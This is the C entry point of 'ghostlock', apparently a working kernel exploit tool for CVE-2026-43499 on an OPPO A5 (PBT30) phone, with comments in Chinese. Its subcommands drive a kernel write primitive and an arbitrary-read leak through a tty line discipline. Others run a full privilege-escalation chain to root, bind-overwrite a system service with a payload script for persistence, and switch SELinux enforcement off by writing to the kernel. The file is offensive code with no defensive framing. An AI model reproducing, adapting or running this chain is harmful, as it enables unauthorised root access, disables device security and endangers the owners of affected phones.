/*
 * main.c — ghostlock 命令行入口（子命令分发）
 *
 * 设计目标：把原先三个互相 popen/exec 的二进制（ghostlock_v70i5 /
 * ghostlock_v78 / ldisc_probe）合并成**一个进程内可复用的库 + 一个 CLI**。
 * 这样做的直接收益（都是 2026-10-24 实测踩过的坑）：
 *   · 不再 exec ⇒ 没有 LD_PRELOAD 继承、没有 shebang 依赖
 *   · 不再 popen ⇒ 没有"timeout 杀 sh 不杀 writer、管道 EOF 等不到"的挂死
 *   · 写原语结果走返回值/指纹页 ⇒ 不再 grep 人类可读文本
 *   · ldisc 安装/泄漏只有一份实现
 *
 * 兼容：旧名字（ghostlock_v70i5 / ghostlock_v78 / ldisc_probe）可通过
 * argv[0] 或符号链接继续工作，脚本无需一次性改完。
 */
#ifndef _GNU_SOURCE
#define _GNU_SOURCE
#endif
#include "gl_common.h"
#include "gl_cred.h"
#include "gl_ldisc.h"
#include "gl_log.h"
#include "gl_prim.h"

#include <errno.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

static void usage(const char *argv0)
{
    fprintf(stderr,
        "ghostlock " GL_VERSION " — CVE-2026-43499 用户态工具（OPPO A5 / PBT30）\n"
        "\n"
        "用法: %s <子命令> [参数...]\n"
        "\n"
        "子命令:\n"
        "  write <addr> <val>        零写原语，单次。返回 0=命中 1=未命中 2=失败\n"
        "  ldisc <slide> [--install] [--leak]\n"
        "                            ldisc 通道：装假 ops 页 / 演示任意读泄漏\n"
        "  cred <slide> [-- cmd...]  完整提权链（拿到 root 后执行 cmd 或驻留）\n"
        "  anchor <slide> [pay] [svc] 链 + 进 init ns + bind 覆盖 + 触发（进程内）\n"
        "  selinux <se> on|off       selinux_enforcing 两步整形（se = 该变量内核地址）\n"
        "  capeff                    打印本进程 CapEff（十六进制）\n"
        "  version | -h\n"
        "\n"
        "判据（都是本工具自己的输出，不需要 grep 文本）:\n"
        "  write    退出码 0 = 子进程执行到 _raw_spin_trylock（T0=0x10001）\n"
        "  cred     输出 ★★★ 命中 + uid=0(root) + CapEff=00000000102d30ff\n"
        "  ldisc    输出 read() 低 32 位非 0 ⇒ 任意读成立\n"
        "\n"
        "日志: 默认 ./gl.log；可用 GL_LOGDIR 指定目录\n"
        "注意: 同一时刻只允许一条链（并发会互相踩 slab）\n",
        argv0);
}

/* slide 合理性闸（★安全阀，2026-10-24 加）：
 * slide 被直接当作"内核地址的加数"用，输错一个字符就是往野地址写 8 字节
 * ⇒ 必然 panic（实测：误传 0xdeadbeef 直接把设备写崩）。
 * 本机实测过的合法 slide 满足：非 0、2MB 对齐、落在扫描窗（8GB）内。
 * 任一不满足就拒绝执行，绝不给"差不多"的地址。
 *
 * ★2026-10-24 修：上界从 4GB 放宽到 8GB。`slide_scan2` 的窗本来就是 8GB，
 *   正是因为**存在 slide > 4GB 的 boot**（实测 0x102600000 / 0x105200000）；
 *   旧上界 0xffffffff 会把这些 boot 判成"不合理"直接拒绝 ⇒ 链根本跑不了。 */
static int slide_sane(unsigned long slide)
{
    /* vivo linear-mode: slide 0 允许（常量已是线性映射别名） */
    if (slide & 0x1fffffUL) return 0;        /* 内核映像 2MB 对齐 */
    if (slide >= GL_SLIDE_MAX) return 0;
    return 1;
}

/* 旧名字兼容：按 argv[0] 分派 */
static const char *legacy_mode(const char *argv0)
{
    const char *b = strrchr(argv0, '/');
    b = b ? b + 1 : argv0;
    if (strstr(b, "v70i5"))  return "write";
    if (strstr(b, "v78"))    return "cred";
    if (strstr(b, "ldisc"))  return "ldisc";
    return NULL;
}

static int cmd_write(int nargs, char **args)
{
    if (nargs < 2) { gl_warn("用法: write <addr> <val>"); return 2; }
    unsigned long addr = strtoul(args[0], NULL, 0);
    unsigned long val  = strtoul(args[1], NULL, 0);
    int r = gl_write(addr, val);
    if (r < 0) return 2;
    return r == 1 ? 0 : 1;
}

static int cmd_ldisc(int nargs, char **args)
{
    if (nargs < 1) { gl_warn("用法: ldisc <slide> [--leak]"); return 2; }
    unsigned long slide = strtoul(args[0], NULL, 0);
    if (!slide_sane(slide))
        gl_die("slide=%#lx 不合理（须非 0 且 2MB 对齐）；拒绝执行以免野地址写内核", slide);
    int want_leak = 0;
    for (int i = 1; i < nargs; i++)
        if (!strcmp(args[i], "--leak")) want_leak = 1;

    int fd = gl_ldisc_open(slide);
    if (fd < 0) return 2;

    if (want_leak) {
        unsigned long lo = gl_ldisc_leak(fd);
        if (lo) gl_info("★ 泄漏值低32位=%#lx ⇒ 完整 VA=%#lx（任意读成立）",
                        lo, GL_LINEAR_BASE + lo);
        else    gl_warn("read() 未返回有效值");
        gl_ldisc_close(fd);
        return lo ? 0 : 1;
    }
    gl_ldisc_close(fd);
    return 0;
}

/* anchor：链 + 进 init ns + bind 覆盖 + 触发（全部在无 cmd 的同一路径里做） */
static int cmd_anchor(int nargs, char **args)
{
    unsigned long slide;
    const char *pay, *svc;

    if (nargs < 1) { gl_warn("用法: anchor <slide> [payload] [svc]"); return 2; }
    slide = strtoul(args[0], NULL, 0);
    pay = (nargs >= 2) ? args[1] : "/data/local/tmp/pay2.sh";
    svc = (nargs >= 3) ? args[2] : "testKit";
    gl_anchor_enable(pay, svc);
    /* ★ 必须 cmd_argc=0：实测带 cmd 会让写原语落空（ldisc 6/6 失败） */
    return gl_cred_root(slide, 0, NULL);
}

static int cmd_cred(int nargs, char **args)
{
    if (nargs < 1) { gl_warn("用法: cred <slide> [-- cmd...]"); return 2; }
    unsigned long slide = strtoul(args[0], NULL, 0);
    if (!slide_sane(slide))
        gl_die("slide=%#lx 不合理（须非 0 且 2MB 对齐）；拒绝执行以免野地址写内核", slide);
    int cmd_argc = 0;
    char **cmd_argv = NULL;

    for (int i = 1; i < nargs; i++) {
        if (!strcmp(args[i], "--")) { cmd_argc = nargs - i - 1; cmd_argv = &args[i + 1]; break; }
    }
    if (cmd_argc > 0 && cmd_argv[0][0] != '/') {
        /* execvp 只查 PATH，不含 CWD：相对路径且确实存在时补 ./ */
        static char buf[512];
        if (access(cmd_argv[0], F_OK) == 0) {
            snprintf(buf, sizeof buf, "./%s", cmd_argv[0]);
            cmd_argv[0] = buf;
        }
    }
    return gl_cred_root(slide, cmd_argc, cmd_argv);
}

/* selinux_enforcing 两步整形：
 *   A 步：把用户页地址写进 [SE+8] ⇒ 命中形态 T0==0x10001（先整形，树结构才可写）
 *   B 步：把目标值写进 [SE]   ⇒ 命中形态 T1==SE
 *   ★A 未落地就做 B 必踩空重启；A 落地后 B miss 不重启、可重试。
 *   ★判据必须"读回 enforce 文件"优先（app 域读不到时退回 T1 判据）。 */
static int cmd_selinux(int nargs, char **args)
{
    if (nargs < 2) { gl_warn("用法: selinux <se> on|off"); return 2; }
    unsigned long se = strtoul(args[0], NULL, 0);
    unsigned long want;
    if (!strcmp(args[1], "off"))      want = 0;
    else if (!strcmp(args[1], "on"))  want = 1;
    else { gl_warn("第三个参数只能是 on 或 off"); return 2; }

    gl_info("selinux_enforcing=%#lx ⇒ 写 %lu（%s）", se, want, want ? "Enforcing" : "Permissive");

    /* A 步：整形（值必须是非 0 且已映射的页地址） */
    int a = 0;
    for (int i = 0; i < 2 && !a; i++) {
        a = gl_write(se + 8, gl_kva_of(GL_FAKE_Q));
        gl_info("A 步第 %d 次：%s", i + 1, a == 1 ? "落地" : "未中");
    }
    if (!a) { gl_warn("A 步连续未落地 ⇒ 不做 B（会踩空重启）"); return 1; }

    /* B 步：写目标值 */
    for (int i = 0; i < 3; i++) {
        int b = gl_write(se, want);
        gl_info("B 步第 %d 次：%s", i + 1, b == 1 ? "落地" : "未中");
        FILE *f = fopen("/sys/fs/selinux/enforce", "r");
        if (f) {
            int cur = -1;
            if (fscanf(f, "%d", &cur) == 1 && (unsigned long)cur == want) { fclose(f); return 0; }
            fclose(f);
        }
    }
    return 1;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGPIPE, SIG_IGN);

    /* 子命令与"第一个参数的下标"：
     *   新名字  ghostlock <cmd> <args...>   ⇒ cmd=argv[1], argi=2
     *   旧名字  ghostlock_v78 <args...>     ⇒ cmd="cred", argi=1（argv[0] 即模式）
     * 用显式 argi 而不是挪 argv 指针——后者在 argc 很小时容易算错（踩过）。 */
    const char *leg = legacy_mode(argv[0]);
    const char *cmd;
    int argi;
    if (leg) {
        cmd = leg;
        argi = 1;
    } else {
        if (argc < 2) { usage(argv[0]); return 2; }
        cmd = argv[1];
        argi = 2;
    }
    int nargs = argc - argi;
    char **args = argv + argi;

    if (!strcmp(cmd, "-h") || !strcmp(cmd, "--help") || !strcmp(cmd, "help")) {
        usage(argv[0]); return 0;
    }
    if (!strcmp(cmd, "version") || !strcmp(cmd, "--version")) {
        printf("ghostlock %s\n", GL_VERSION); return 0;
    }
    if (!strcmp(cmd, "capeff")) {
        printf("CapEff: %016lx\n", gl_cred_capeff()); return 0;
    }

    gl_log_open("gl.log");

    int rc;
    if      (!strcmp(cmd, "write"))   rc = cmd_write(nargs, args);
    else if (!strcmp(cmd, "ldisc"))   rc = cmd_ldisc(nargs, args);
    else if (!strcmp(cmd, "cred"))    rc = cmd_cred(nargs, args);
    else if (!strcmp(cmd, "anchor"))  rc = cmd_anchor(nargs, args);
    else if (!strcmp(cmd, "selinux")) rc = cmd_selinux(nargs, args);
    else { gl_warn("未知子命令：%s", cmd); usage(argv[0]); rc = 2; }

    gl_log_close();
    return rc;
}
